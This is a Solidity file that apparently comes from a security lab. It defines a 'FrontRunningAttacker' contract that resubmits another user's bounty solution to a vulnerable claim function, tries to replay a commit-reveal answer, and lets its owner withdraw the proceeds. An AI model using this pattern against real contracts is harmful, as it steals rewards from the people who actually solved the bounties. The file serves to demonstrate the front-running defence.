// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.38;

interface IVulnerableFrontRunningBounty {
    function claim(bytes32 solution) external;
}

interface ISecureCommitRevealBounty {
    function reveal(bytes32 solution, bytes32 salt) external;
}

contract FrontRunningAttacker {
    address public immutable owner;

    constructor() {
        owner = msg.sender;
    }

    function frontRun(IVulnerableFrontRunningBounty bounty, bytes32 solution) external {
        bounty.claim(solution);
    }

    function copyReveal(ISecureCommitRevealBounty bounty, bytes32 solution, bytes32 salt) external {
        bounty.reveal(solution, salt);
    }

    function withdrawFunds() external {
        require(msg.sender == owner, "Not authorized");
        uint256 amount = address(this).balance;
        require(amount > 0, "No funds");

        (bool success,) = payable(owner).call{value: amount}("");
        require(success, "Transfer failed");
    }

    receive() external payable {}
}
